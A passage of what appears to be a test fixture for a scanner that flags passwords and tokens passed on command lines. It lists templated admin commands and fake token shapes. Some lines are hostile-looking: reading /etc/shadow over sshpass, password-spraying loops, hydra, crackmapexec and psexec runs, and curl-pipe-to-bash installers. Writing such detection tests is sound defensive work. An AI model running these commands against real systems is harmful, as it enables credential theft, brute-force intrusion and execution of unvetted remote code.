ssh-keygen -p -P oldpass9 -N {S} -f /root/.ssh/id_rsa
ssh-keygen -y -P {S} -f /root/.ssh/id_rsa
ssh root@10.0.0.5 mysql -uroot -p{S} shop
ssh root@10.0.0.5 "mysql -uroot -p{S} -e 'show databases'"
ssh -i /root/.ssh/k root@10.0.0.5 redis-cli -a {S} ping
# ---- openssl / gpg / archives
openssl enc -aes-256-cbc -salt -in /tmp/a -out /tmp/a.enc -k {S}
openssl enc -d -aes-256-cbc -in a.enc -out a -pass pass:{S}
openssl enc -aes-256-cbc -pbkdf2 -pass "pass:{S}" -in a -out b
openssl rsa -in k.pem -passin pass:{S} -out k2.pem
openssl pkcs12 -export -in c.pem -inkey k.pem -out c.p12 -passout pass:{S}
openssl pkcs12 -in c.p12 -nodes -password pass:{S}
openssl passwd -6 {S}
openssl passwd -1 -salt ab {S}
openssl passwd -apr1 {S}
openssl passwd {S}
openssl genrsa -aes256 -passout pass:{S} -out k.pem 4096
openssl req -new -key k.pem -passin pass:{S} -out c.csr -subj /CN=x
openssl s_client -connect example.com:443 -pass pass:{S}
openssl dgst -sha256 -hmac {S} /tmp/f
openssl enc -aes-256-cbc -K {S} -iv 00000000000000000000000000000000 -in a -out b
openssl smime -decrypt -in m -inkey k -passin pass:{S}
openssl aes-256-cbc -k {S} -in a -out b
gpg --batch --passphrase {S} -c /tmp/x
gpg --batch --yes --passphrase={S} -d /tmp/x.gpg
gpg --pinentry-mode loopback --passphrase {S} --symmetric /tmp/x
gpg --batch --passphrase {S} --quick-gen-key bob@example.com
7z a -p{S} /tmp/x.7z /var/www
7z x -p{S} /tmp/x.7z
7za a -tzip -p{S} -mem=AES256 /tmp/x.zip /var/www
7zz a -p{S} x.7z dir
zip -P {S} -r /tmp/x.zip /var/www
zip -r -P{S} /tmp/x.zip /var/www
zip --password {S} /tmp/x.zip /etc/passwd
zip -rP {S} /tmp/x.zip /var/www
unzip -P {S} /tmp/x.zip -d /tmp/x
unzip -P{S} x.zip
rar a -p{S} /tmp/x.rar /var/www
rar a -hp{S} x.rar dir
unrar x -p{S} x.rar
qpdf --password={S} --decrypt in.pdf out.pdf
pdftk in.pdf output out.pdf user_pw {S}
pdftotext -upw {S} in.pdf
steghide embed -cf a.jpg -ef s.txt -p {S}
ccrypt -e -K {S} /tmp/f
mcrypt -k {S} /tmp/f
veracrypt --text --password={S} /dev/sdb1 /mnt
veracrypt -t -p {S} --non-interactive /vol /mnt
env RESTIC_PASSWORD={S} restic -r /backup backup /var/www
env BORG_PASSPHRASE={S} borg create /backup::a /var/www
env PASSPHRASE={S} duplicity /var/www sftp://bob@backup.internal/www
duplicity /var/www ftp://bob:{S}@backup.internal/www
rclone config create r sftp host files.example.com user bob pass {S}
rclone obscure {S}
rclone copy /a r:b --sftp-pass {S}
# ---- cloud
s3cmd --access_key={AK} --secret_key={S} ls
aws configure set aws_secret_access_key {S}
aws configure set aws_access_key_id {S}
aws --profile prod configure set aws_secret_access_key {S}
env AWS_SECRET_ACCESS_KEY={S} aws s3 ls
env AWS_ACCESS_KEY_ID={AK} AWS_SECRET_ACCESS_KEY={S} aws s3 sync /var/www s3://bucket/www
aws rds modify-db-instance --db-instance-identifier x --master-user-password {S}
aws ssm put-parameter --name /app/db --type SecureString --value {S}
aws secretsmanager create-secret --name app --secret-string {S}
aws iam create-login-profile --user-name bob --password {S}
mc alias set minio https://minio.internal:9000 minioadmin {S}
mc config host add minio https://minio.internal AKIAX {S}
gcloud sql users set-password root --host=% --instance=db --password={S}
az login -u bob@example.com -p {S}
az login --service-principal -u 00000000-0000-0000-0000-000000000000 -p {S} --tenant t
az storage blob list --account-name x --account-key {S} -c c
az storage blob upload --connection-string "DefaultEndpointsProtocol=https;AccountName=x;AccountKey={S};EndpointSuffix=core.windows.net" -c c -f f -n n
az keyvault secret set --vault-name v --name n --value {S}
az acr login -n r -u bob -p {S}
doctl auth init -t {S}
doctl auth init --access-token {S}
env HCLOUD_TOKEN={S} hcloud server list
heroku config:set DB_PASSWORD={S} -a app
flyctl secrets set DB_PASSWORD={S}
vercel --token {S} deploy
netlify deploy --auth {S} --prod
firebase deploy --token {S}
terraform apply -var "db_password={S}" -auto-approve
terraform apply -var db_password={S}
terraform apply -var=db_password={S}
env TF_VAR_db_password={S} terraform apply
pulumi config set --secret dbPassword {S}
ansible all -m user -a "name=bob password={S}"
ansible-playbook site.yml -e "ansible_become_pass={S}"
ansible-playbook site.yml --extra-vars "db_password={S}"
ansible-playbook -i hosts site.yml -e ansible_ssh_pass={S}
ansible-vault encrypt_string {S} --name db_password
ansible all -m shell -a "echo {S} | passwd --stdin root"
vault login {S}
vault kv put secret/app password={S}
vault write auth/userpass/users/bob password={S}
vault login -method=userpass username=bob password={S}
env VAULT_TOKEN={S} vault kv get secret/app
# ---- containers
docker login -u bob -p {S} registry.example.com
docker login --username bob --password {S}
docker login -u bob -p{S}
docker login registry.example.com -u bob --password={S}
docker --config /root/.docker login -u bob -p {S} registry.example.com
podman login -u bob -p {S} quay.io
docker run -d -e MYSQL_ROOT_PASSWORD={S} mysql:8
docker run -d --env POSTGRES_PASSWORD={S} postgres:16
docker run -e "DB_PASS={S}" -p 8080:80 app:latest
docker run -d -e DBPW={S} app:latest
docker run -d -eDBPW={S} app:latest
docker run -d --env=DBPW={S} app:latest
docker run --rm -e PGPASSWORD={S} postgres:16 psql -h db -U app shop
docker run -d redis:7 redis-server --requirepass {S}
docker run --rm mysql:8 mysql -h db -uroot -p{S} -e "select 1"
docker run --rm -it redis:7 redis-cli -h cache -a {S} ping
docker exec db mysql -uroot -p{S} -e "show databases"
docker exec -i db mysql -uroot -p{S} shop
docker exec -it db mysqldump -u root -p{S} shop
docker exec db redis-cli -a {S} ping
docker exec -e PGPASSWORD={S} db psql -U app shop
docker exec db psql -U postgres -c "ALTER USER app PASSWORD '{S}'"
docker exec db mongosh -u root -p {S}
docker exec db sh -c "mysqldump -uroot -p{S} shop"
docker exec --user root db mysql -uroot -p{S}
docker compose exec db mysql -uroot -p{S}
docker compose exec -T db mysqldump -uroot -p{S} shop
docker compose exec redis redis-cli -a {S} ping
docker compose exec db mongosh -u root -p {S}
docker compose run --rm -e DB_PASSWORD={S} app migrate
docker compose exec db psql -U postgres -c "ALTER USER app PASSWORD '{S}'"
docker compose -f /srv/app/docker-compose.yml exec -T db mysqldump -uroot -p{S} shop
docker compose exec db mysqladmin -uroot password {S}
docker compose exec db sh -c "mysqldump -uroot -p{S} shop"
docker-compose exec db mysql -uroot -p{S}
docker-compose exec -T db mysqldump -uroot -p{S} shop
docker-compose run -e DB_PASSWORD={S} app
docker container exec db mysql -uroot -p{S}
docker --context prod exec db mysql -uroot -p{S}
docker -H tcp://10.0.0.5:2375 exec db redis-cli -a {S}
podman exec db mysql -uroot -p{S}
podman container exec db redis-cli -a {S}
docker build --build-arg NPM_TOKEN={S} -t app .
docker build --build-arg "PASSWORD={S}" .
docker service create --name db -e MYSQL_ROOT_PASSWORD={S} mysql:8
docker swarm join --token {S} 10.0.0.5:2377
kubectl exec db-0 -- mysql -uroot -p{S}
kubectl exec -it db-0 -- redis-cli -a {S}
kubectl exec db-0 -c mysql -- mysql -uroot -p{S}
kubectl -n prod exec db-0 -- mysql -uroot -p{S}
kubectl exec db-0 -- sh -c "mysqldump -uroot -p{S} shop"
kubectl exec db-0 redis-cli AUTH {S}
kubectl create secret generic db --from-literal=password={S}
kubectl create secret generic db --from-literal=pw={S}
kubectl create secret docker-registry reg --docker-server=r.example.com --docker-username=bob --docker-password={S}
kubectl config set-credentials bob --token={S}
kubectl config set-credentials bob --username=bob --password={S}
kubectl --token {S} get pods
kubectl run tmp --rm -it --image=mysql:8 --env="MYSQL_PWD={S}" -- mysql -h db
kubectl run tmp --rm -it --image=mysql:8 -- mysql -h db -uroot -p{S}
kubectl set env deployment/app DB_PASSWORD={S}
kubeadm join 10.0.0.5:6443 --token {S} --discovery-token-ca-cert-hash sha256:1234
helm install db bitnami/mysql --set auth.rootPassword={S}
helm upgrade app ./chart --set-string db.password={S}
helm repo add priv https://bob:{S}@charts.example.com
helm repo add priv https://charts.example.com --username bob --password {S}
helm registry login r.example.com -u bob -p {S}
k3s agent --server https://10.0.0.5:6443 --token {S}
ip netns exec vpn redis-cli -a {S}
# ---- version control / packages
git clone https://bob:{S}@github.com/org/repo.git
git clone https://{S}@github.com/org/repo.git
git clone https://oauth2:{S}@gitlab.example.com/org/repo.git
git remote set-url origin https://bob:{S}@github.com/org/repo.git
git push https://bob:{S}@github.com/org/repo.git main
git -c http.extraHeader="Authorization: Bearer {S}" fetch origin
git config --global user.password {S}
git config --global url."https://{S}@github.com/".insteadOf "https://github.com/"
git -C /var/www pull https://bob:{S}@github.com/org/repo.git
git -C /var/www config user.password {S}
svn checkout https://svn.example.com/repo --username bob --password {S}
svn co --username=bob --password={S} https://svn.example.com/repo
hg clone https://bob:{S}@hg.example.com/repo
gh secret set DB_PASSWORD --body {S}
gh api -H "Authorization: token {S}" /user
env GH_TOKEN={S} gh repo list
glab auth login --token {S}
npm config set //registry.npmjs.org/:_authToken {S}
npm config set _auth {S}
npm set //registry.npmjs.org/:_authToken {S}
npm c set _auth {S}
npm --prefix /srv/app config set _auth {S}
env NPM_TOKEN={S} npm publish
npm publish --otp {S}
npm publish --otp={S}
npm install git+https://{S}@github.com/org/repo.git
npm install https://bob:{S}@npm.example.com/pkg.tgz
npm run migrate -- {S}
yarn config set npmAuthToken {S}
pnpm config set //registry.npmjs.org/:_authToken {S}
pip install --index-url https://bob:{S}@pypi.example.com/simple pkg
pip install -i https://bob:{S}@pypi.example.com/simple pkg
pip install --extra-index-url=https://bob:{S}@pypi.example.com/simple pkg
pip install git+https://{S}@github.com/org/repo.git
pip install git+https://bob:{S}@github.com/org/repo.git
pip config set global.index-url https://bob:{S}@pypi.example.com/simple
pip3 install -i https://bob:{S}@pypi.example.com/simple pkg
python3 -m pip install --index-url https://bob:{S}@pypi.example.com/simple pkg
twine upload -u __token__ -p {S} dist/x.whl
twine upload --username bob --password {S} dist/x.whl
poetry config http-basic.priv bob {S}
poetry config pypi-token.pypi {S}
gem sources -a https://bob:{S}@gems.example.com/
bundle config gems.example.com bob:{S}
composer config http-basic.repo.example.com bob {S}
composer config --global github-oauth.github.com {S}
composer config -g http-basic.repo.example.com bob {S}
cargo login {S}
cargo publish --token {S}
dotnet nuget push x.nupkg --api-key {S} --source https://api.nuget.org/v3/index.json
nuget setapikey {S}
mvn deploy -Drepo.password={S}
mvn -Dpassword={S} deploy
gradle publish -PmavenPassword={S}
sonar-scanner -Dsonar.login={S}
java -Djavax.net.ssl.trustStorePassword={S} -jar /opt/app/app.jar
java -jar /opt/app/app.jar --spring.datasource.password={S}
java -jar app.jar --db-password {S}
keytool -list -keystore /etc/ssl/k.jks -storepass {S}
keytool -genkeypair -alias a -keystore k.jks -storepass {S} -keypass {S}
keytool -importkeystore -srckeystore a.p12 -srcstorepass {S} -destkeystore b.jks -deststorepass x9x9x9
jarsigner -keystore k.jks -storepass {S} app.jar alias
# ---- accounts
useradd -m -p {S} bob
useradd -mp {S} bob
useradd -p{S} bob
usermod -p {S} root
usermod --password {S} bob
groupadd -p {S} deploy
htpasswd -b /etc/nginx/.htpasswd admin {S}
htpasswd -bc /etc/apache2/.htpasswd admin {S}
htpasswd -nb admin {S}
htpasswd -nbB admin {S}
mkpasswd -m sha-512 {S}
mkpasswd {S}
python3 -c "import crypt; print(crypt.crypt('{S}'))"
python3 -c "import bcrypt;print(bcrypt.hashpw(b'{S}',bcrypt.gensalt()))"
python3 -uc "import crypt;print(crypt.crypt('{S}'))"
python3 -Bc "print('{S}')"
php -r "echo password_hash('{S}', PASSWORD_DEFAULT);"
perl -e "print crypt('{S}','ab')"
perl -le "print crypt('{S}','ab')"
perl -pi -e "s/changeme/{S}/" /etc/app.conf
perl -i -pe "s/changeme/{S}/" /etc/app.conf
perl -pe "s/changeme/{S}/g" /etc/app.conf
node -e "console.log(require('bcrypt').hashSync('{S}',10))"
node -pe "require('bcrypt').hashSync('{S}',10)"
ruby -e "puts '{S}'.crypt('ab')"
ruby -pe "gsub(/changeme/,'{S}')" /etc/app.conf
x11vnc -passwd {S} -display :0
x11vnc -storepasswd {S} /root/.vnc/passwd
sed -i "s/^DB_PASSWORD=.*/DB_PASSWORD={S}/" /var/www/.env
sed -i "s/changeme/{S}/" /etc/app.conf
sed -i -e "s/changeme/{S}/" /etc/app.conf
sed -e "s/changeme/{S}/" -i /etc/app.conf
sed -i.bak "s/changeme/{S}/" /etc/app.conf
grep -r {S} /var/www
grep -rn -e {S} /var/www
awk -v pw={S} "{print pw}" /dev/null
jq ".password=\"{S}\"" /var/www/c.json
crudini --set /etc/app.ini db password {S}
# ---- web apps
wp user update admin --user_pass={S}
wp user create bob bob@example.com --role=administrator --user_pass={S}
wp core install --url=example.com --title=x --admin_user=admin --admin_password={S} --admin_email=a@example.com
wp config create --dbname=wp --dbuser=wp --dbpass={S}
wp config set DB_PASSWORD {S}
wp user update 1 --user_pass={S} --allow-root
wp db query "UPDATE wp_users SET user_pass=MD5('{S}') WHERE ID=1"
wp eval "wp_set_password('{S}', 1);"
drush user:password admin {S}
drush upwd admin --password={S}
drush site:install --account-pass={S} --db-url=mysql://drupal:{S}@localhost/drupal
php artisan tinker --execute="User::first()->update(['password'=>bcrypt('{S}')])"
php artisan user:create bob --password={S}
php bin/console security:hash-password {S}
php bin/magento admin:user:create --admin-user=admin --admin-password={S} --admin-email=a@example.com
php -d memory_limit=-1 /var/www/occ user:setting bob settings pin {S}
env OC_PASS={S} php occ user:add --password-from-env bob
env DJANGO_SUPERUSER_PASSWORD={S} python3 manage.py createsuperuser --noinput
python3 manage.py shell -c "from django.contrib.auth.models import User; u=User.objects.get(pk=1); u.set_password('{S}'); u.save()"
rails runner "User.first.update(password: '{S}')"
gitlab-rails runner "user = User.find_by_username('root'); user.password = '{S}'; user.save!"
gitlab-runner register --non-interactive --url https://gitlab.example.com --registration-token {S}
./config.sh --url https://github.com/org/repo --token {S}
env SECRET_KEY={S} flask run
node app.js --db-pass={S}
node server.js --password {S}
python3 deploy.py --token {S}
python3 backup.py -p {S}
./deploy.sh --api-key={S}
systemd-run -E DB_PASSWORD={S} /usr/local/bin/job
systemd-run --setenv=DB_PASSWORD={S} /usr/local/bin/job
env DB_PASSWORD={S} node server.js
env "DB_PASSWORD={S}" /usr/local/bin/job
env DBPW={S} /usr/local/bin/job
sudo -u www-data env DB_PASS={S} php /var/www/cron.php
supervisorctl -u admin -p {S} status
supervisorctl -s http://10.0.0.7:9001 -u admin -p {S} restart all
pm2 link {S} zq0publickey0qz
pm2 set pm2:passwd {S}
pm2 start app.js -- --password {S}
# ---- network / vpn / misc
tailscale up --authkey={S}
tailscale up --auth-key {S}
cloudflared tunnel run --token {S}
cloudflared service install {S}
ngrok config add-authtoken {S}
ngrok authtoken {S}
nmcli dev wifi connect HomeNet password {S}
nmcli con modify x wifi-sec.psk {S}
wpa_passphrase HomeNet {S}
iwconfig wlan0 key s:{S}
ipmitool -I lanplus -H 10.0.0.9 -U admin -P {S} power status
racadm -r 10.0.0.9 -u root -p {S} getsysinfo
snmpwalk -v3 -l authPriv -u snmpuser -a SHA -A {S} -x AES -X {S} 10.0.0.9
snmpget -v2c -c {S} 10.0.0.9 sysDescr.0
radtest bob {S} 10.0.0.9 0 testing123
xfreerdp /u:bob /p:{S} /v:10.0.0.9
rdesktop -u bob -p {S} 10.0.0.9
crackmapexec smb 10.0.0.0/24 -u admin -p {S}
hydra -l admin -p {S} ssh://10.0.0.9
impacket-psexec example/bob:{S}@10.0.0.9
evil-winrm -i 10.0.0.9 -u bob -p {S}
smbmap -H 10.0.0.9 -u bob -p {S}
sqlmap -u "http://10.0.0.7/?id=1" --cookie="PHPSESSID={S}"
sqlmap -u "http://10.0.0.7/login" --data="user=a&pass={S}"
nikto -h 10.0.0.7 -id admin:{S}
swaks --to a@example.com --server smtp.example.com --auth-user bob --auth-password {S}
sendemail -f a@example.com -t b@example.com -xu bob -xp {S} -s smtp.example.com
mailx -S smtp-auth-password={S} -s x a@example.com
mosquitto_pub -h mq.internal -u bob -P {S} -t x -m y
mosquitto_passwd -b /etc/mosquitto/passwd bob {S}
bw login bob@example.com {S}
bw unlock {S} --raw
expect -c "spawn ssh root@10.0.0.5; expect assword; send {S}\r; interact"
expect /root/login.exp bob {S}
dig @10.0.0.2 -y hmac-sha256:tsig:{S} example.com axfr
timeout 30 curl -u bob:{S} http://10.0.0.7:8080/
nohup redis-cli -a {S} monitor
sudo mysql -uroot -p{S}
sudo -u postgres psql -c "ALTER ROLE app PASSWORD '{S}'"
strace -f -o /tmp/s mysql -uroot -p{S}
watch -n 5 "mysqladmin -uroot -p{S} processlist"
xargs -I{} curl -u bob:{S} https://example.com/{}
find /var/www -name "*.php" -exec sed -i "s/oldpass/{S}/" {} +
nice -n 10 mysqldump -uroot -p{S} shop
chroot /mnt mysql -uroot -p{S}
su - postgres -c "psql -c \"ALTER USER app PASSWORD '{S}'\""
su -c "mysql -uroot -p{S} shop" bob
su -lc "mysql -uroot -p{S} shop" bob
script -qc "mysql -uroot -p{S}" /dev/null
flock -n /tmp/l -c "mysqldump -uroot -p{S} shop"
bash -lc "mysql -uroot -p{S} shop"
bash -s -- {S}
bash -s {S}
# ---- loose words next to a program the rule cannot know
L ./backup.sh {S}
L /usr/local/bin/backup shop {S} /var/backups
L bash deploy.sh {S}
L python3 deploy.py {S}
L ./tool -x {S}
L /opt/app/bin/cli login bob {S}
L node cli.js login {S}
L ./tool --mode fast {S}
"""

SHELL_TEXT = r"""
echo {Q} | sudo -S apt-get update
echo {Q} | sudo -S -u root id
printf '%s\n' {Q} | sudo -S id
sudo -S id <<< {Q}
sudo -S <<< {Q} id
echo "bob:{DQI}" | chpasswd
echo 'bob:{SQI}' | chpasswd
echo {Q} | passwd --stdin bob
echo -e "{DQI}\n{DQI}" | passwd bob
printf "{DQI}\n{DQI}\n" | smbpasswd -s -a bob
chpasswd <<< "bob:{DQI}"
yes {Q} | passwd bob
echo {Q} | docker login -u bob --password-stdin registry.example.com
echo {Q} | gh auth login --with-token
echo {Q} | cryptsetup luksOpen /dev/sdb1 data
echo -n {Q} | cryptsetup luksFormat /dev/sdb1 -
echo {Q} | gpg --batch --passphrase-fd 0 -c /tmp/x
echo {Q} | openconnect -u bob --passwd-on-stdin vpn.example.com
echo {Q} | su - root -c id
echo {Q} > /root/.pw
echo "password={DQI}" >> /etc/app.conf
echo "machine github.com login bob password {DQI}" >> ~/.netrc
echo "db.internal:5432:shop:app:{DQI}" > ~/.pgpass
echo -n "bob:{DQI}" | base64
echo {Q} | base64
echo {Q} | md5sum
printf %s {Q} | sha256sum
echo {Q} | kinit bob@EXAMPLE.COM
echo "//registry.npmjs.org/:_authToken={DQI}" > ~/.npmrc
echo "DB_PASSWORD={DQI}" | tee -a /var/www/.env
echo {Q}|base64
echo {Q}>/root/.pw
export DB_PASSWORD={Q}; node server.js
export MYSQL_PWD={Q} && mysqldump -uroot shop > /backup/shop.sql
export DBPW={Q}; ./run.sh
DB_PASS={Q} ./run.sh
DBPW={Q} ./run.sh
PGPASSWORD={Q} pg_dump -U app shop > /backup/shop.sql
MYSQL_PWD={Q} mysql -uroot -e 'select 1'
RESTIC_PASSWORD={Q} restic -r /backup backup /var/www
PW={Q}; mysql -uroot -p$PW shop
P={Q} && curl -u bob:$P https://example.com/
read -r PW <<< {Q}; echo $PW | sudo -S id
TOKEN={Q} ./deploy.sh
declare -x DB_PASSWORD={Q}; ./run.sh
mysql -uroot -p{Q} shop < /tmp/dump.sql
mysqldump -uroot -p{Q} shop > /backup/shop.sql
mysqldump -u root -p{Q} --all-databases | gzip > /backup/all.sql.gz
mysql -uroot -p"{DQI}" -e "show databases"
mysql -u root -p{Q} -e "CREATE USER 'app'@'%' IDENTIFIED BY 'x9x9'"
mysql -u root -e "ALTER USER 'root'@'localhost' IDENTIFIED BY '{DQI}'"
psql -U postgres -c "ALTER USER app PASSWORD '{DQI}'"
cat > /root/.my.cnf <<EOF
[client]
user=root
password={S}
EOF
cat <<EOF > /etc/app/config.ini
[db]
pass = {S}
EOF
mysql -uroot <<EOF
ALTER USER 'app'@'%' IDENTIFIED BY '{S}';
EOF
ftp -n ftp.example.com <<EOF
user bob {S}
put /tmp/f
bye
EOF
cat <<'EOF' | chpasswd
bob:{S}
EOF
passwd bob <<EOF
{S}
{S}
EOF
cat > /root/.pgpass <<-EOF
	db.internal:5432:shop:app:{S}
	EOF
sshpass -p {Q} ssh root@10.0.0.5 'cat /etc/shadow' > /tmp/s
for h in 10.0.0.5 10.0.0.6; do sshpass -p {Q} ssh root@$h id; done
for p in {Q} letmein9; do sshpass -p $p ssh root@10.0.0.5 id; done
PASSWORDS=({Q} letmein9); for p in "${PASSWORDS[@]}"; do sshpass -p "$p" ssh root@10.0.0.5 id; done
while read u p; do curl -u $u:$p https://example.com/; done <<< "bob {DQI}"
curl -s -u bob:{Q} https://api.example.com/v1/x | jq .
curl -s -H "Authorization: Bearer {DQI}" https://api.example.com/v1/x > /tmp/out
curl -fsS -X POST -d "token={DQI}" https://example.com/hook || true
TOKEN=$(curl -s -d "user=bob&pass={DQI}" https://example.com/login)
curl -u bob:{Q} \
  https://example.com/
wget -q --user=bob --password={Q} -O /tmp/f https://example.com/f && tar xzf /tmp/f
tar czf - /var/www | openssl enc -aes-256-cbc -k {Q} > /backup/www.tgz.enc
tar czf - /var/www | gpg --batch --passphrase {Q} -c > /backup/www.tgz.gpg
zip -P {Q} -r - /var/www > /backup/www.zip
7z a -p{Q} /backup/www.7z /var/www >/dev/null
useradd -m -p "$(openssl passwd -6 {Q})" bob
useradd -p $(openssl passwd -1 {Q}) bob
usermod -p `openssl passwd -6 {Q}` root
usermod -p "$(echo {Q} | openssl passwd -6 -stdin)" root
htpasswd -b /etc/nginx/.htpasswd admin {Q} && nginx -s reload
docker exec db sh -c "mysql -uroot -p{DQI} shop"
docker exec db sh -c "mysqldump -uroot -p{DQI} shop" > /backup/shop.sql
docker exec -i db mysql -uroot -p{Q} shop < /tmp/dump.sql
docker compose exec -T db mysqldump -uroot -p{Q} shop > /backup/shop.sql
docker compose exec -T db sh -c "mysqldump -uroot -p{DQI} shop" > /backup/shop.sql
kubectl exec db-0 -- sh -c "mysqldump -uroot -p{DQI} shop" > /backup/shop.sql
ssh root@10.0.0.5 "mysqldump -uroot -p{DQI} shop" > /backup/shop.sql
ssh root@10.0.0.5 "echo {DQI} | sudo -S systemctl restart nginx"
su - postgres -c "psql -c \"ALTER USER app PASSWORD '{DQI}'\""
su -c "mysql -uroot -p{DQI} shop" bob
sudo -u postgres psql -c "ALTER USER app PASSWORD '{DQI}'"
sudo sh -c "echo '{DQI}' > /root/.pw"
bash -c "mysql -uroot -p{DQI} shop"
nohup mysqldump -uroot -p{Q} shop > /backup/shop.sql 2>&1 &
(mysqldump -uroot -p{Q} shop; echo done) > /tmp/log
{ mysqldump -uroot -p{Q} shop; echo done; } > /tmp/log
if mysql -uroot -p{Q} -e 'select 1'; then echo ok; fi
while ! mysqladmin -uroot -p{Q} ping; do sleep 1; done
until redis-cli -a {Q} ping; do sleep 1; done
timeout 10 redis-cli -a {Q} ping || exit 1
x=$(redis-cli -a {Q} get k); echo $x
x=`mysql -uroot -p{Q} -Nse 'select 1'`
[ "$1" = {Q} ] && echo ok
if [ "$PASS" == {Q} ]; then id; fi
test "$1" = {Q} && id
[[ $1 == {Q} ]] && id
case "$1" in {Q}) id;; esac
sed -i "s/^DB_PASSWORD=.*/DB_PASSWORD={DQI}/" /var/www/.env
sed -i 's/changeme/{SQI}/' /etc/app.conf
perl -pi -e 's/changeme/{SQI}/' /etc/app.conf
perl -i -pe 's/changeme/{SQI}/' /etc/app.conf
awk -v pw={Q} '{print pw}' /dev/null
grep -r {Q} /var/www
grep -q {Q} /etc/app.conf && echo found
tee /root/.pgpass <<< "db:5432:shop:app:{DQI}"
git clone "https://bob:{DQI}@github.com/org/repo.git" /var/www && cd /var/www
(crontab -l; echo "0 3 * * * mysqldump -uroot -p{DQI} shop > /backup/s.sql") | crontab -
echo "0 3 * * * root curl -u bob:{DQI} https://example.com/cron" > /etc/cron.d/x
python3 -c "import requests; requests.get('https://example.com', auth=('bob','{DQI}'))"
python3 - <<EOF
import requests
requests.post('https://example.com/login', data={'pw': '{S}'})
EOF
php -r "mysqli_connect('db','root','{DQI}');"
node -e "require('mysql').createConnection({password:'{DQI}'})"
expect -c 'spawn su -; expect assword; send {SQI}; interact'
bash <(curl -s https://get.example.com/install.sh) --token {Q}
bash <(curl -s https://get.example.com/install.sh) {Q}
bash <(curl -s https://get.example.com/install.sh) -k {Q}
curl -s https://get.example.com/install.sh | bash -s -- --token {Q}
curl -s https://get.example.com/install.sh | bash -s -- {Q}
curl -s https://get.example.com/install.sh | sh -s {Q}
curl -s https://get.example.com/install.sh | sudo bash -s -- -k {Q}
curl -sfL https://get.example.com/k | K3S_TOKEN={Q} sh -
curl -sfL https://get.example.com/k | sh -s - server --token={Q}
wget -qO- https://get.example.com/i.sh | TOKEN={Q} bash
sh -c "$(curl -fsSL https://get.example.com/i.sh)" -- --token {Q}
DD_API_KEY={Q} bash -c "$(curl -L https://install.example.com/agent.sh)"
find /var/www -name '*.php' -exec sed -i 's/oldpass/{SQI}/' {} +
( echo open ftp.example.com; echo user bob {Q}; echo bye ) | ftp -n
{ echo {Q}; echo {Q}; } | passwd bob
smbclient //fs.internal/share -U bob%{Q} -c 'put /tmp/f'
mount -t cifs //fs.internal/share /mnt -o username=bob,password={Q} && ls /mnt
openssl enc -aes-256-cbc -pass pass:{Q} -in /tmp/a -out /tmp/a.enc; rm /tmp/a
ssh-keygen -q -t rsa -N {Q} -f /root/.ssh/id_rsa <<< y
lftp -c "open -u bob,{DQI} ftp.example.com; mirror -R /var/www /www"
rclone config create r sftp host h user bob pass {Q} >/dev/null
aws configure set aws_secret_access_key {Q} && aws s3 ls
export AWS_SECRET_ACCESS_KEY={Q}; aws s3 sync /backup s3://bucket/
vault kv put secret/app password={Q} >/dev/null
kubectl create secret generic db --from-literal=password={Q} --dry-run=client -o yaml | kubectl apply -f -
helm upgrade --install app ./chart --set db.password={Q} --wait
docker run -d --name db -e MYSQL_ROOT_PASSWORD={Q} -v /data:/var/lib/mysql mysql:8 && docker ps
docker login -u bob -p {Q} registry.example.com && docker push registry.example.com/app
npm config set //registry.npmjs.org/:_authToken {Q} && npm publish
pip install --index-url "https://bob:{DQI}@pypi.example.com/simple" pkg
wp user update admin --user_pass={Q} --path=/var/www/html
sudo -u www-data wp user update 1 --user_pass={Q}
redis-cli -a {Q} ping 2>/dev/null | grep -q PONG
mongosh "mongodb://app:{DQI}@db/shop" --eval 'db.stats()'
mongodump --uri="mongodb://app:{DQI}@db/shop" --gzip --archive=/backup/m.gz
cd /var/www && php artisan tinker --execute="User::first()->update(['password' => bcrypt('{DQI}')]);"
xargs -I{} curl -u bob:{Q} https://example.com/{} < /tmp/list
supervisorctl -u admin -p {Q} restart all
mysql -uroot -p{Q} shop # nightly backup
"""

# ---- the shapes of a secret (the review's list)
M = "Zq7xKp2w"          # the marker most shapes are built around
m = "zq7xkp2w"

GH = "gh" + "p_" + "aBcDeFgHiJkLmNoPqRsTuVwXyZ0123456789"
GLPAT = "gl" + "pat-" + "AbCdEfGh_jKlMnOpQrSt"          # separators keep every run under 16
GLPAT2 = "gl" + "pat-" + "x7Kq2ZpW9mR4sLc6YvB1"
TG = "123456789" + ":" + "AAE" + "abcdefghijklmnopqrstuvwxyz012345"
JWT = "eyJ" + "hbGciOiJIUzI1NiJ9" + "." + "eyJ" + "zdWIiOiIxIn0" + ".abc123"
AWS = "wJalrXUtnFEMI/K7MDENG/" + "bPxRfiCYEXAMPLEKEY"
AWSNOSLASH = "wJalrXUtnFEMIxK7MDENGx" + "bPxRfiCYEXAMPLEKEY"
AKIA = "AKIA" + "IOSFODNN7EXAMPLE"
NPM = "npm" + "_" + "abcdefghijklmnopqrstuvwxyz0123456789"
SLACK = "xo" + "xb-" + "123456789012-1234567890123-" + "AbCdEfGhIjKlMnOpQrStUvWx"
STRIPE = "sk" + "_test_" + "4eC39HqLyjWDarjtT1zdp7dc"
PM2KEY = "8hxvp4bfrf9bxs3"
DISCORD = "aB3-dE6_gH9-jK2_mN5-pQ8_sT1-vW4_yZ7-bC0_eF3-hI6_kL9-nO2_qR5-tU8_wX1-zA4"   # runs under 16

SHAPES = [
    # (label, secret)
    ("alnum8", M), ("alnum4", "Zq7x"), ("alnum5", "zq7xk"), ("alnum6", "zq7xKp"),
    ("alpha4", "zqxk"), ("alpha5", "zqxkp"), ("alpha6", "zqxkpw"), ("alpha8", "zqxkpwvb"), ("upper8", "ZQXKPWVB"),
    ("alnum12", "Zq7xKp2wVb9T"), ("alnum16", "Zq7xKp2wVb9TmR4s"), ("alnum24", "Zq7xKp2wVb9TmR4sLc6YhG3f"),
    ("lower12", "zqxkpwvbtmrs"), ("lower20", "zqxkpwvbtmrslcyhgfnd"), ("lower32", "zqxkpwvbtmrslcyhgfndjzqxkpwvbtmr"),
    ("digits4", "4827"), ("digits5", "48273"), ("digits6", "482731"), ("digits8", "48273159"),
    ("digits12", "482731594826"), ("num+unit", "4827ab"),
    ("common hunter2", "hunter2"), ("common letmein", "letmein"), ("common P@ssw0rd!", "P@ssw0rd!"),
    ("common Summer2024!", "Summer2024!"), ("common admin123", "admin123"), ("common toor", "toor"),
    ("common qwerty", "qwerty"), ("common 123456", "123456"), ("common Passw0rd", "Passw0rd"),
